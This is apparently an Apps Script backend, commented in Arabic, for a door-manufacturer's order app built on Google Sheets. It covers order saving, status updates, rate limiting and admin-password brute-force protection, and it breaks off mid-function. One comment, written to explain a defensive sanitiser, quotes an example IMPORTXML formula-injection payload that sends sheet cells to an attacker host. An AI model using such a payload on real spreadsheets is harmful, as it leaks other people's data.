/**
 * ============================================================
 *  WPC Doors App — Order Receiver
 *  El-Korashy for UPVC Doors & Windows
 * ============================================================
 *
 *  السكريبت ده مربوط بشيت WPC_Door_Orders_2026.
 *  بيستقبل الطلبات من التطبيق وبيكتبها بالإنجليزي في تبويبين:
 *    Orders       : سطر واحد لكل طلب (الملخّص)
 *    Order_Items  : سطر لكل صنف جوه الطلب
 *
 *  التبويبات بتتعمل لوحدها أول ما يوصل أول طلب — مش محتاج تعملها بإيدك.
 *
 *  عمود Status في تبويب Orders بيتحدّد من شاشة «🔒 المصنع» جوه التطبيق
 *  (كلمة السر بتتظبط من Script Properties باسم ADMIN_PW — شوف adminPw_ تحت). القيم:
 *      New          → طلب جديد
 *      Received     → تم استلام الطلب
 *      In Progress  → تحت التنفيذ (دخل الإنتاج)
 *      Ready        → جاهز للتحميل
 *      Delivered    → تم التسليم
 *      Cancelled    → ملغي
 *  تقدر كمان تكتبها بإيدك في الشيت مباشرة.
 *  وعمود Note to Distributor لو كتبت فيه حاجة هتظهرله كمان.
 *
 *  ⚠️ ده سكريبت منفصل تمامًا عن سكريبت تطبيق الـ UPVC.
 *     متستخدمش نفس الرابط للاتنين عشان الطلبات ما تتخلطش.
 */

// أكواد بنود الخدمة على الباب — بتتحسب في الفلوس بس، مش في عدد القطع
// نسخة السكربت اللي على جوجل. التطبيق بيقراها في الـping ويقارنها بنسخته،
// وبيقول للمصنع لو السكربت المنشور قديم — الناس مش بتفتكر عملت
// Deploy ▸ New version ولا لأ، وده أوحش نوع مشكلة: التطبيق شغّال والسيرفر
// ناقص حاجة. **لازم** تزوّد الرقم ده كل مرة السكربت ده يتغيّر.
var SRV_BUILD_ = 'v409';   // v409: الطلبات المحذوفة خرجت من المسح التلقائي (قرار صاحب التطبيق)

var CUT_SERVICE_CODE_ = 'CUT';
var WOOD_SERVICE_CODE_ = 'WOOD';
var PRINT_SERVICE_CODE_ = 'PRINT';
function isServiceCode_(code){
  var c = String(code || '');
  return c === CUT_SERVICE_CODE_ || c === WOOD_SERVICE_CODE_ || c === PRINT_SERVICE_CODE_;
}
/* ⚠️ الباب A015 اتغيّر كوده لـA013. الشيت لسه فيه صفوف قديمة مكتوب فيها
   A015 (أصناف طلبات + صف رصيد في المخزن). من غير تطبيع، الرصيد بيتقسم نصين:
   صف قديم على A015 وصف جديد على A013 — والخصم بيروح على واحد والبيع من
   التاني، فالمصنع يبيع أبواب مش موجودة. بنعتبرهم كود واحد في كل مقارنة. */
var DOOR_CODE_ALIASES_ = { 'A015': 'A013' };
function doorCode_(c){
  var k = String(c == null ? '' : c).trim();
  return DOOR_CODE_ALIASES_[k] || k;
}
var DOOR_STD_HEIGHT_ = 215;   // الارتفاع الاستاندر — أي ارتفاع غيره معناه قص
var SHEET_ORDERS = 'Orders';
var SHEET_ITEMS  = 'Order_Items';
var SHEET_ERRORS = 'Errors';
var SHEET_STOCK  = 'Stock';        // أرصدة المخزن الجاهزة للتسليم خلال ٤٨ ساعة
var SHEET_PRICES = 'Prices';       // أسعار الكتالوج — مصدر واحد لكل الأجهزة
var HEAD_PRICES  = ['Prices JSON', 'Updated At'];

var HEAD_STOCK = ['Code', 'Size', 'Qty', 'Updated'];
var COL_STOCK_QTY     = 3;
var COL_STOCK_UPDATED = 4;
var TZ           = 'Africa/Cairo';

// الحالات المسموحة — أي حاجة غيرها بتترفض.
// ⚠️ قبل كده كانت e.parameter.status بتتكتب في الشيت زي ما هي من غير أي تحقق.
// يعني طلب فيه غلطة إملائية أو نداء متعمّد كان يقدر يكتب أي نص في عمود الحالة،
// وساعتها التطبيق مش هيعرف الحالة دي: البادج بيطلع بالنص الخام، وقفل التعديل
// (LOCKED_EDIT_STATUSES) مش هيشتغل، والأرشفة الأوتوماتيك عند «Delivered» مش
// هتحصل — فالطلب يفضل معلّق في حالة ملهاش معنى ومحدش واخد باله.
var VALID_STATUSES = ['New', 'Received', 'In Progress', 'Ready', 'Delivered', 'Cancelled'];
var ROD_LEN      = 2.20;   // الطول الافتراضي — الطول الفعلي بيجي مع كل صنف في it.rodCm
// ⚠️⚠️ كلمة سر شاشة المصنع مابقتش مكتوبة في الكود.
//
// السبب: الملف ده متسجّل في مستودع GitHub عام على الإنترنت — يعني أي حد يفتح
// الرابط كان يشوف كلمة السر مكتوبة صريحة. مافيش تعقيد في كلمة السر بيحمي من ده.
//
// دلوقتي بتتقري من Script Properties (إعدادات المشروع في Apps Script نفسه،
// مش بتتحفظ في أي ملف ولا بتترفع على GitHub).
//
// إزاي تظبطها (مرة واحدة بس):
//   ١) افتح محرر Apps Script بتاع المشروع
//   ٢) من الشمال: ⚙️ Project Settings
//   ٣) انزل لـ "Script Properties" → Add script property
//   ٤) Property = ADMIN_PW   |   Value = كلمة السر اللي تختارها
//   ٥) Save، وبعدين Deploy → New deployment
//
// لو ما ظبطتهاش، شاشة المصنع هترفض الدخول وهتقول لك تظبطها — بدل ما تشتغل
// بكلمة سر معروفة للعالم كله.
function adminPw_() {
  var v = PropertiesService.getScriptProperties().getProperty('ADMIN_PW');
  return v ? String(v) : '';
}

// ⚠️ أرقام أعمدة تبويب Orders (تبدأ من ١). لو زوّدت أو رتّبت الأعمدة
// في HEAD_ORDERS تحت، لازم تظبّط الأرقام دي معاها.
var COL_STATUS   = 11;   // Status
var COL_NOTE     = 12;   // Note to Distributor
var COL_UPDATED  = 15;   // Status Updated   // كلمة سر شاشة المصنع — غيّرها من هنا لو حبيت
var PRICE_NOTE   = 'الأسعار بعاليه حسب وقت التسعير وغير ملزمة إلا في حالة سداد المبلغ كامل أو نصفه.';

var HEAD_ORDERS = [
  'Order No', 'Date', 'Time', 'Distributor', 'Phone', 'Region',
  'Warehouse', 'Total Qty', 'Total Rods', 'Total Amount', 'Status', 'Note to Distributor', 'Pricing Terms', 'Message', 'Status Updated',
  'Archived', 'Customer', 'Order Note', 'Customer Phone', 'Superseded', 'Replaces Order', 'Display No', 'Edit Count', 'Edited At', 'Due Date',
  'Customer Region', 'Artwork Completed At', 'Artwork Purged At', 'Archived At', 'Deleted At', 'Deleted Prev Status'
];
// ⚠️ الأعمدة دي كانت أرقام مكتوبة بالنص جوه الكود (getRange(r, 8)…).
// أول ما حد يزوّد عمود في نص الجدول، الكتابة كانت بتروح للخانة الغلط في
// صمت: «إجمالي الكمية» فوق «المخزن»، أو الكمية فوق «متاح؟». بقت مسمّاة
// هنا وtest/sheet-columns.mjs بيربط كل واحدة باسم عمودها.
// الأعمدة التلاتة اللي قراءة القايمة بتعدّيها (تقيلة ومحدش بيقراها من القايمة).
// الأسامي هي المصدر — أرقامها بتتحسب، فزيادة عمود قبلها مابتكسرش القراءة.
var GAP_COLS_ = ['Pricing Terms', 'Message', 'Status Updated'];
// مشتق من الأسامي نفسها — مش رقم مكتوب. لو الفجوة ماكانتش تلات أعمدة ورا
// بعض (حد زوّد عمود بينهم) بنرجع لقراءة الجدول كله: أبطأ، بس صح.
var GAP_FIRST_COL_ = (function () {
  var i = HEAD_ORDERS.indexOf(GAP_COLS_[0]);
  if (i < 0) return 0;
  for (var k = 1; k < GAP_COLS_.length; k++) {
    if (HEAD_ORDERS[i + k] !== GAP_COLS_[k]) return 0;   // مش ورا بعض
  }
  return i + 1;
})();

var COL_DATE       = 2;   // تاريخ الطلب
var COL_PHONE      = 5;   // تليفون الموزّع (صاحب الجهاز)
var COL_TOTAL_QTY  = 8;
var COL_TOTAL_RODS = 9;
var COL_TOTAL_AMT  = 10;

var COL_ARCHIVED = 16;
var COL_ARCHIVED_AT = 29;  // يوم الأرشفة — المسح التلقائي بعد ٣٠ يوم بيعتمد عليه
var COL_DELETED_AT  = 30;  // يوم النقل لأرشيف المحذوف (فاضي = مش محذوف)
var COL_DEL_PREV    = 31;  // حالة الطلب قبل الحذف — بنرجّع بها الرصيد عند الاسترجاع
var COL_CUSTOMER = 17;   // اسم صاحب الأوردر لو مختلف عن صاحب الجهاز
var COL_ORDNOTE  = 18;   // ملاحظات العميل على الطلب   // Y/N — بيتحدّد أوتوماتيك لما الحالة تبقى Delivered، أو يدوي من زرار الأرشفة
var COL_CUST_PHONE = 19; // رقم تليفون صاحب الأوردر لو مختلف عن صاحب الجهاز
var COL_SUPERSEDED = 20; // علامة "الطلب ده اتعدّل وعنده نسخة جديدة" — بتتحط لما نقدرش نمسح الطلب القديم أوتوماتيك (لسه دخل التنفيذ)
var COL_REPLACES = 21;   // لو الطلب ده جه بدل تعديل طلب قديم، بيتحط هنا رقم الطلب القديم — عشان المصنع يعرف إنه تعديل مش طلب جديد مستقل
var COL_DISPLAY_NO = 22; // رقم الطلب "العادي" التسلسلي (1، 2، 3...) اللي بيبان للعميل/المصنع بدل كود الطلب الداخلي الطويل
var COL_EDIT_COUNT  = 23; // عدد مرات التعديل — بيتورّث من الطلب الأصلي وبيزيد ١ مع كل تعديل
var COL_EDITED_AT   = 24; // تاريخ آخر تعديل. الطلب المعدّل بياخد تاريخ الطلب الأصلي عن قصد،
                          // فتاريخ التعديل نفسه مكانش متسجّل في أي مكان. بيبان في المستند
                          // جنب الرقم المركّب: «52/1 — التعديل رقم 1 بتاريخ ...»
                          // العمود بيتضاف تلقائي لأي شيت قديم (شوف sheet_ تحت).

var COL_DUE = 25;          // ميعاد التسليم (yyyy-MM-dd). الافتراضي تاريخ الطلب + ١٤ يوم، والمصنع بيعدّله من شاشته.
var COL_ART_COMPLETED = 27;
var COL_ART_PURGED = 28;
var COL_CUST_REGION = 26;  // عنوان صاحب الأوردر لو «عميل آخر» — حقل مستقل زي Customer Phone. الطلبات القديمة فاضية.
                          // العمود بيتضاف تلقائي لأي شيت قديم (شوف sheet_ فوق) والطلبات القديمة بتفضل فاضية
                          // لحد ما المصنع يكتب ميعادها (التطبيق بيطلب منه ده أول ما يفتح شاشة المصنع).
var DUE_DEFAULT_DAYS_ = 14;

// يوم + ن بالتقويم الميلادي من غير أي تحويل توقيت (نفس درس باج setOrderMeta)
function addDaysIso_(iso, n) {
  var p = String(iso).split('-');
  var d = new Date(Date.UTC(Number(p[0]), Number(p[1]) - 1, Number(p[2]) + n));
  return Utilities.formatDate(d, 'UTC', 'yyyy-MM-dd');
}
// بيرجّع التاريخ لو شكله yyyy-MM-dd وصح، وإلا نص فاضي
function cleanIsoDate_(v) {
  var t = String(v == null ? '' : v).trim();
  if (!/^\d{4}-\d{2}-\d{2}$/.test(t)) return '';
  var p = t.split('-'), m = Number(p[1]), d = Number(p[2]);
  if (m < 1 || m > 12 || d < 1 || d > 31) return '';
  return t;
}

var HEAD_ITEMS = [
  'Order No', 'Date', 'Distributor', 'Type', 'Item', 'Colour Code',
  'Size', 'Included with Door', 'Milling', 'Unit', 'Qty', 'Unit Price', 'Line Total', 'Available',
  'Frame (cm)', 'Bror', 'Frame Height (cm)', 'Width (cm)', 'Produced Qty', 'Door Height (cm)',
  'For Door Width (cm)', 'Item Note', 'Print Image', 'Engraving Image', 'Received Qty'
];
var COL_ITEM_PRINTART = 23; // كود/رابط صورة الطباعة (للأبواب المطبوعة بس) — بيتملى من رفع الصورة في التطبيق
var COL_ITEM_RECEIVED = 25; // «المستلم» — اللي العميل استلمه فعلًا من الصنف (من صفر لحد الكمية). التقارير بتحسب على المتبقي = الكمية - المستلم

var COL_ITEM_QTY = 11;     // الكمية — ومعاها Unit Price وLine Total ورا بعض
                           // (بيتكتبوا التلاتة مرة واحدة، شوف syncItemQty_)
var COL_ITEM_WIDTH = 18;  // العرض بالسم كرقم خام (بس للأبواب) — بيتستخدم لخصم/رجوع رصيد المخزون بدقة
var COL_ITEM_AVAIL = 14;   // عمود "متاح؟" في تبويب Order_Items — Y/N، بيتحدّث من شاشة المصنع
var COL_ITEM_PRODUCED = 19; // عمود "الكمية المنتجة" — رقم من صفر لحد الكمية المطلوبة، بيتحدّث من شاشة المصنع
var COL_ITEM_DOORHEIGHT = 20; // ارتفاع الضلفة (سم) — اختياري، بس للأبواب المقاس القياسي (لو مختلف عن الاستاندر 210)
// عمودين جداد (v28) بيخزّنوا قيمة الحلق/البرور خام (منفصلين عن نص "Included with Door" الإنجليزي)
// عشان شاشة المصنع تقدر تعرضهم في عمودين منفصلين بالعربي بدل نص متلاصق واحد

/* ============================================================
   حماية كلمة سر المصنع من محاولات التخمين (brute force)
   بعد كل محاولة غلط بنستنى شوية قبل الرد (بتزيد كل مرة)، ولو المحاولات
   الغلط عدّت حد معيّن في ١٠ دقايق بنقفل الدخول تمامًا ١٥ دقيقة.
   ============================================================ */
// بتمنع Formula Injection: أي نص حر من العميل (اسم/ملاحظة) بيتكتب في الشيت،
// لو بيبدأ بـ = أو + أو - أو @ جوجل شيتس ممكن تفسّره كصيغة (formula) بدل نص عادي.
// بنحط علامة اقتباس (') قبله عشان يتخزن كنص حرفي زي ما هو، بالظبط زي ما بيحصل بالفعل لرقم الموبايل تحت.
// تنسيق تاريخ آمن. قبل كده كان الكود بينادي Utilities.formatDate(new Date(cell)) على طول،
// فأي صف فيه خانة تاريخ فاضية أو مكتوبة غلط بالإيد كان بيرمي استثناء يوقّع الرد كله —
// يعني شاشة المصنع وكل التقارير بتفضل فاضية بسبب صف واحد بايظ.
function fmtDate_(v) {
  try {
    if (v === '' || v === null || v === undefined) return '';
    var d = (v instanceof Date) ? v : new Date(v);
    if (isNaN(d.getTime())) return '';
    return Utilities.formatDate(d, TZ, 'yyyy-MM-dd');
  } catch (err) { return ''; }
}

// الكيبورد العربي بيكتب أرقام هندية (٠١٢٣٤٥٦٧٨٩). لو رقم موبايل اتسجّل كده،
// الشطر بـ /\D/g كان بيمسحه بالكامل (لأنها مش أرقام لاتينية) فيفضل فاضي —
// والموزع ده مايلاقيش طلباته أبدًا ولا يقدر يلغي طلب.
// بنحوّلها للاتينية الأول، فالسجلات القديمة بترجع تشتغل من غير ما نلمس الشيت.
function digitsOnly_(v) {
  return String(v == null ? '' : v)
    .replace(/[\u0660-\u0669]/g, function (d) { return String(d.charCodeAt(0) - 0x0660); })
    .replace(/[\u06F0-\u06F9]/g, function (d) { return String(d.charCodeAt(0) - 0x06F0); })
    .replace(/\D/g, '');
}

function sanitizeCell_(s) {
  s = String(s == null ? '' : s);
  // بنضيف \t و\r كمان: جوجل شيت بيتجاهل المسافات في أول الخانة، فـ "\t=CMD" لسه
  // بيتقري كصيغة. الشرط القديم كان بيفوّتها.
  if (/^[\s]*[=+\-@\t\r]/.test(s)) return "'" + s;
  return s;
}

// ⚠️ ثغرة كانت هنا: تنظيف الصيغ (sanitizeCell_) كان متطبّق على 4 حقول بس
// (الاسم، صاحب الأوردر، ملاحظات العميل، ملاحظة الصنف). باقي الحقول اللي الموزع
// بيكتبها بإيده — «المنطقة»، ونص الرسالة، وتليفون صاحب الأوردر، واسم الصنف والكود
// والمقاس — كانت بتتكتب في الشيت زي ما هي.
// و endpoint الـ newOrder مفتوح من غير كلمة سر (لازم يفضل كده عشان الموزعين
// يقدروا يبعتوا)، يعني أي حد يقدر يبعت طلب فيه صيغة زي:
//     =IMPORTXML("https://evil.example/?d="&A1&B1, "//x")
// وأول ما موظف المصنع يفتح الشيت، جوجل بينفّذ الصيغة ويسرّب بيانات الصفوف لسيرفر بره.
// الحل: ننظّف الصف كله — كل خانة نصية بتعدّي على sanitizeCell_، والأرقام والتواريخ
// بتفضل زي ما هي عشان الجمع والترتيب في الشيت ما يتكسرش.
function sanitizeRow_(row) {
  return row.map(function (v) {
    return (typeof v === 'string') ? sanitizeCell_(v) : v;
  });
}

// بيرجّع رقم الطلب "العادي" التسلسلي الجاي (1، 2، 3...) — بيتخزن في Script Properties وبيتزوّد بأمان.
// ملحوظة: من غير قفل هنا عمدًا — اللي بينادي الدالة دي (doPost / doGet لأكشن newOrder) ماسك
// LockService.getScriptLock() أصلًا على العملية كلها، فقفل تاني جوّه كان ممكن يعمل قفل مزدوج.
// أول مرة (لو مفيش رقم متخزّن قبل كده) بيبدأ من عدد الطلبات الموجودة فعلاً في الشيت عشان الترقيم يكمل من عندهم مش يرجع لـ١.
function nextOrderDisplayNo_(sh) {
  var props = PropertiesService.getScriptProperties();
  var cur = props.getProperty('ORDER_DISPLAY_NO_SEQ');
  if (cur === null) {
    // ⚠️ كان بياخد أول رقم من عدد صفوف الشيت (last - 1). لكن تعديل الطلب بيمسح
    // صف الطلب القديم، فعدد الصفوف دايمًا أقل من أكبر رقم اتصرف فعلاً. يعني لو
    // العدّاد اتصفّر (نسخة جديدة من السكريبت أو مسح خصائصه) الترقيم كان بيرجع
    // لورا وطلبين مختلفين ياخدوا نفس الرقم. بنقرا أكبر رقم موجود بجد بدل كده.
    cur = String(maxOrderDisplayNo_(sh));
  }
  var next = Number(cur) + 1;
  props.setProperty('ORDER_DISPLAY_NO_SEQ', String(next));
  return next;
}

// أكبر رقم طلب متصرّف فعلاً في الشيت. بتتنادى مرة واحدة بس (أول مرة يتظبط
// فيها العدّاد)، فقراية العمود كله هنا مش بتكلّف حاجة على الطلبات العادية.
function maxOrderDisplayNo__orig_(sh) {
  var last = sh.getLastRow();
  if (last < 2) return 0;
  var vals = sh.getRange(2, COL_DISPLAY_NO, last - 1, 1).getValues();
  var mx = 0;
  for (var i = 0; i < vals.length; i++) {
    var n = Number(vals[i][0]);
    if (isFinite(n) && n > mx) mx = n;
  }
  return mx;
}

// ⚠️ المشكلة اللي كانت في النسخة القديمة: العدّاد والقفل كانوا عامّين على السكريبت
// كله. يعني أي حد يعمل ١٥ محاولة غلط كان بيقفل شاشة المصنع على الموظفين كلهم ١٥
// دقيقة — هجمة تعطيل بسيطة جدًا وبتتكرر على طول.
//
// النظام الجديد بطبقتين:
//   • طبقة الجهاز: ٥ محاولات غلط من نفس الجهاز → الجهاز ده يتقفل ١٥ دقيقة.
//     المهاجم بيتقفل، والموظف على جهازه مش متأثر خالص.
//   • طبقة عامة: مافيش قفل نهائي أبدًا — بس تأخير بيكبر مع عدد المحاولات الغلط
//     (لحد ٨ ثواني). يعني التخمين بيبقى بطيء جدًا، والموظف اللي بيكتب كلمة السر
//     الصح بيدخل على طول من غير ما يستنى.
// النتيجة: التخمين أصعب من الأول، ومافيش طريقة تقفل الشاشة على المصنع.
function checkAdminPw_(pw, devId) {
  var cache = CacheService.getScriptCache();
  var pwReal = adminPw_();

  // كلمة السر مش متظبّطة في Script Properties — بلّغ بوضوح بدل ما تقبل أي حاجة
  if (!pwReal) return false;

  var dev = String(devId || '').replace(/[^A-Za-z0-9_-]/g, '').slice(0, 40) || 'nodev';
  var devFailKey = 'adm_f_' + dev;
  var devLockKey = 'adm_l_' + dev;
  var globFailKey = 'adm_fail_count';

  // الجهاز ده مقفول؟
  var lockedUntil = Number(cache.get(devLockKey) || 0);
  if (lockedUntil && Date.now() < lockedUntil) return false;

  if (String(pw || '') === pwReal) {
    cache.remove(devFailKey);
    cache.remove(devLockKey);
    return true;
  }

  // فشل: زوّد العدّادين
  var devFails = Number(cache.get(devFailKey) || 0) + 1;
  cache.put(devFailKey, String(devFails), 900);              // نافذة ١٥ دقيقة للجهاز
  if (devFails >= 5) {
    cache.put(devLockKey, String(Date.now() + 15 * 60000), 1200);   // اقفل الجهاز ده بس
  }

  var globFails = Number(cache.get(globFailKey) || 0) + 1;
  cache.put(globFailKey, String(globFails), 600);            // نافذة ١٠ دقايق عامة
  // تأخير عام بيكبر مع المحاولات — بيبطّأ التخمين من غير ما يقفل على حد
  Utilities.sleep(Math.min(globFails * 400, 8000));
  return false;
}

// مقارنة صامتة بكلمة السر — من غير عدّادات ولا تأخير.
// بتتستخدم بس في المسارات اللي المستخدم العادي بيعدي منها كمان (زي «تابع طلبك»
// وإلغاء الطلب برقم الموبايل)، عشان مانعاقبش الموزع العادي بتأخير 8 ثواني
// وإحنا أصلًا مش بنطلب منه كلمة سر. لو مفيش كلمة سر مبعوتة بترجّع false على طول.
function isAdminPwQuiet_(pw) {
  var real = adminPw_();
  return !!(real && String(pw || '') === real);
}

// بيرجّع رسالة الخطأ المناسبة لشاشة المصنع
function adminPwError_() {
  if (!adminPw_()) {
    return 'كلمة سر المصنع مش متظبّطة على السيرفر — افتح Apps Script → Project Settings → Script Properties وضيف ADMIN_PW';
  }
  return 'كلمة السر غلط';
}

/* ============================================================
   حدود الاستخدام (حماية من العبث)
   ============================================================
   المسارات دي مفتوحة من غير كلمة سر عن قصد — الموزّع لازم يقدر يبعت طلب
   ويتابعه من غير ما يحفظ كلمة سر. بس ده معناه إن أي حد معاه الرابط يقدر:
     • يغرق الشيت بطلبات وهمية
     • يجرّب أرقام موبايل واحد ورا التاني لحد ما يلاقي طلبات ويلغيها
   الحدود دي بتخلّي العبث ده غير عملي، وواسعة كفاية إن الاستخدام الحقيقي
   (حتى لو الموزّع بعت عشر طلبات ورا بعض، أو طابور الانتظار فضّى نفسه)
   عمره ما يوصلها.
   ============================================================ */
var RATE_LIMITS_ = {
  uploadPrint: {limit:40,window:600},
  printRead: {limit:240,window:600},
  newOrder:    { limit: 40,  window: 600 },   // ٤٠ طلب في ١٠ دقايق للجهاز
  listPhone:   { limit: 120, window: 600 },   // ١٢٠ استعلام في ١٠ دقايق
  cancelOrder: { limit: 20,  window: 600 }    // ٢٠ إلغاء في ١٠ دقايق
};

// معرّف الجهاز اللي التطبيق بيبعته. لو مش موجود بنستعمل دلو مشترك بحد أوسع
// عشان ما نقفلش على ناس بسبب نسخة قديمة من التطبيق مش بتبعت المعرّف.
function rateKey_(kind, devId) {
  var dev = String(devId || '').replace(/[^A-Za-z0-9_-]/g, '').slice(0, 40);
  return 'rl_' + kind + '_' + (dev || 'shared');
}

// بترجّع true لو مسموح، false لو الجهاز عدّى الحد.
function rateOk__orig_(kind, devId) {
  try {
    var conf = RATE_LIMITS_[kind];
    if (!conf) return true;
    var dev = String(devId || '').replace(/[^A-Za-z0-9_-]/g, '').slice(0, 40);
    var limit = dev ? conf.limit : conf.limit * 5;   // الدلو المشترك أوسع
    var cache = CacheService.getScriptCache();
    var key = rateKey_(kind, devId);
    var n = Number(cache.get(key) || 0) + 1;
    cache.put(key, String(n), conf.window);
    return n <= limit;
  } catch (e) { return true; }   // الكاش مش متاح؟ ما نوقفش الشغل
}

var RATE_MSG_ = 'محاولات كتير في وقت قصير — استنى شوية وجرّب تاني';

// فحص شكل الطلب قبل ما يتكتب في الشيت. الهدف: طلب مشوّه أو ضخم مايبوّظش
// الشيت ولا ياكل وقت التنفيذ.
var MAX_ITEMS_ = 300;          // أكبر طلب حقيقي عندنا كان ١٥ صنف
var MAX_TEXT_  = 500;          // أطول نص معقول في أي خانة
function orderShapeError_(o) {
  if (!o || typeof o !== 'object') return 'بيانات الطلب مش مقروءة';
  if (!o.id || String(o.id).length > 60) return 'كود الطلب مش صحيح';
  var items = o.items;
  if (!items || !items.length) return 'الطلب مفيهوش أصناف';
  if (items.length > MAX_ITEMS_) return 'عدد الأصناف أكبر من المسموح';
  var fields = ['name', 'phone', 'region', 'customer', 'note', 'customerPhone', 'customerRegion'];
  for (var i = 0; i < fields.length; i++) {
    var v = o[fields[i]];
    if (v != null && String(v).length > MAX_TEXT_) return 'حقل «' + fields[i] + '» أطول من المسموح';
  }
  try{validateOrderArtwork_(o);}catch(eArt){return eArt.message||'مرفق التصميم غير مكتمل';}
  return '';
}

/* ============================================================
   استقبال الطلب من التطبيق
   ============================================================ */
function doPost_orig_(e) {
  artReqReset_();
  try{var routed=JSON.parse(e.postData.contents);if(routed.action==='factoryArtStage294')return json(handleFactoryArtStage294_(routed));if(routed.action==='createOrder294'||routed.action==='createReceipt294')return json(handleAtomicCreate294_(routed));}catch(routeError){return json({ok:false,error:String(routeError.message||routeError)});}

  var lock = LockService.getScriptLock();
  try {
    // القفل بيمنع إن طلبين يوصلوا في نفس اللحظة ويكتبوا فوق بعض
    perfWait_(lock,20000);

    var body = JSON.parse(e.postData.contents);

    // رفع صورة الطباعة — بتتخزّن في جوجل درايف وبيرجع كودها، والتطبيق بيحط الكود في صنف الباب
    if(body.action==='uploadPrint'){
      if(!rateOk_('uploadPrint',body.dev))return json({ok:false,error:RATE_MSG_});
      return json(uploadPrintPrivate_(body));
    }
    if (body.action !== 'newOrder' || !body.order) {
      return json({ ok: false, error: 'Unknown action' });
    }
    assertLegacySubmission294_(body.order.id);
    if (!rateOk_('newOrder', body.dev)) return json({ ok: false, error: RATE_MSG_ });
    var shapeErr = orderShapeError_(body.order);
    // permanent = مفيش فايدة من إعادة المحاولة، شكل الطلب نفسه غلط.
    // (بعكس حد الاستخدام أو انقطاع النت — دول بيتصلّحوا بالمحاولة تاني)
    if (shapeErr) return json({ ok: false, error: shapeErr, permanent: true });

    var saved = saveOrder_(body.order);
    return json({ ok: true, id: body.order.id, displayNo: saved.displayNo, editCount: saved.editCount });

  } catch (err) {
    logError_(err);
    return json({ ok: false, error: String(err) });
  } finally {
    try { lock.releaseLock(); } catch (e2) {}
  }
}

/* ============================================================
   قراءة الطلبات (للاستخدام لاحقًا لو حبيت التطبيق يعرضها)
   ============================================================ */
function doGet_orig_(e) {
  artReqReset_();
  var cb = (e && e.parameter && e.parameter.callback) || '';
  try {
    var action = (e && e.parameter && e.parameter.action) || 'ping';

    if(action==='factoryEditSnapshot294'||action==='factoryEditCommit294'||action==='factoryEditReceipt294')return reply(handleFactoryEdit294_(e),cb);
    if(action==='factoryCutQuote294')return reply(handleCutQuote294_(e),cb);
    if(action==='factoryArtStatus294')return reply(handleFactoryArtStatus294_(e.parameter),cb);
    if(action==='createOrder294'||action==='createReceipt294')return reply(handleAtomicCreate294_(e.parameter),cb);
    if (action === 'ping') {
      return reply({ ok: true, msg: 'WPC orders script is running', srv: SRV_BUILD_, capabilities:{tombstones327:true,reviseOrder294:PropertiesService.getScriptProperties().getProperty('ATOMIC_CREATE_294_ENABLED')==='REVIEWED',atomicCreate294:PropertiesService.getScriptProperties().getProperty('ATOMIC_CREATE_294_ENABLED')==='REVIEWED',customerRegionV1:true,privateArtworkV1:true,engravingArtworkV1:true,artworkRetentionV1:PropertiesService.getScriptProperties().getProperty('ART_RETENTION_POLICY')==='READY_72H_PERMANENT_V1',deletedArchiveV1:true} }, cb);
    }

    if(action==='printStatus'||action==='printRead'){
      if(!rateOk_('printRead',e.parameter.dev))return reply({ok:false,error:RATE_MSG_},cb);
      try{return reply(handlePrivateArt_(action,e.parameter),cb);}catch(eArt){return reply({ok:false,error:'تعذّر قراءة التصميم بشكل آمن'},cb);}
    }
    // إضافة طلب جديد عبر GET (JSONP) — بديل مضمون الرد لطلب POST العادي،
    // عشان التطبيق يقدر يتأكد فعليًا إن الطلب وصل قبل ما يقول للموزع "تم الإرسال".
    if (action === 'newOrder') {
      var lockNO = LockService.getScriptLock();
      try {
        perfWait_(lockNO,20000);
        var orderNO = JSON.parse(String(e.parameter.payload || '{}'));
        assertLegacySubmission294_(orderNO.id);
        if (!rateOk_('newOrder', e.parameter.dev)) return reply({ ok: false, error: RATE_MSG_ }, cb);
        var shapeErrNO = orderShapeError_(orderNO);
        if (shapeErrNO) return reply({ ok: false, error: shapeErrNO, permanent: true }, cb);
        var savedNO = saveOrder_(orderNO);
        return reply({ ok: true, id: orderNO.id, displayNo: savedNO.displayNo, editCount: savedNO.editCount }, cb);
      } catch (errNO) {
        logError_(errNO);
        return reply({ ok: false, error: String(errNO) }, cb);
      } finally {
        try { lockNO.releaseLock(); } catch (eNO) {}
      }
    }

    // تحديث حالة الطلب — من شاشة المصنع
    if (action === 'setStatus') {
      if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) {
        return reply({ ok: false, error: adminPwError_() }, cb);
      }
      var lock = LockService.getScriptLock();
      try {
        perfWait_(lock,15000);
        var shS = sheet_(SHEET_ORDERS, HEAD_ORDERS);
        var r = findRow_(shS, e.parameter.id);
        if (r < 0) return reply({ ok: false, error: 'الطلب مش موجود' }, cb);
        var newStatus = String(e.parameter.status || '');
        if (VALID_STATUSES.indexOf(newStatus) < 0) {
          return reply({ ok: false, error: 'حالة غير معروفة: ' + newStatus }, cb);
        }
        // ⚠️ الإلغاء عن طريق cancelOrder/deleteOrder كان بيرجّع الرصيد، لكن تغيير
        // الحالة لـ Cancelled من هنا مكانش بيرجّعه — فالرصيد يفضل مخصوم لطلب
        // ملغي. بنمشي على نفس القاعدة: الملغي بيرجّع رصيده، والراجع من الإلغاء
        // لحالة نشطة بيتخصم تاني. المُسلَّم فعليًا مالوش رصيد يرجع.
        var oldStatus = String(shS.getRange(r, COL_STATUS).getValue() || '');
        if (newStatus !== oldStatus) {
          if (newStatus === 'Cancelled' && oldStatus !== 'Delivered') {
            adjustStockForOrderId_(e.parameter.id, +1);
          } else if (oldStatus === 'Cancelled' && newStatus !== 'Cancelled') {
            adjustStockForOrderId_(e.parameter.id, -1);
          }
        }
        artStatusTransition_(shS,r,String(e.parameter.id),oldStatus,newStatus,true);
        shS.getRange(r, COL_STATUS).setValue(newStatus);
        artStatusTransition_(shS,r,String(e.parameter.id),oldStatus,newStatus);
        shS.getRange(r, COL_UPDATED).setValue(new Date());
        var archivedNow = false;
        if (newStatus === 'Delivered') {          // تسليم الطلب = أرشفة أوتوماتيك
          shS.getRange(r, COL_ARCHIVED).setValue('Y');
          shS.getRange(r, COL_ARCHIVED_AT).setValue(new Date());   // يوم الأرشفة — للمسح التلقائي بعد ٣٠ يوم
          archivedNow = true;
        }
        return reply({ ok: true, id: e.parameter.id, status: newStatus, archived: archivedNow }, cb);
      } finally {
        try { lock.releaseLock(); } catch (e2) {}
      }
    }

    // أرشفة/إرجاع طلب يدويًا (📦 أرشفة أو ↩️ رجّع من الأرشيف)
    if (action === 'archiveOrder') {
      if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) {
        return reply({ ok: false, error: adminPwError_() }, cb);
      }
      var lockAR = LockService.getScriptLock();
      try {
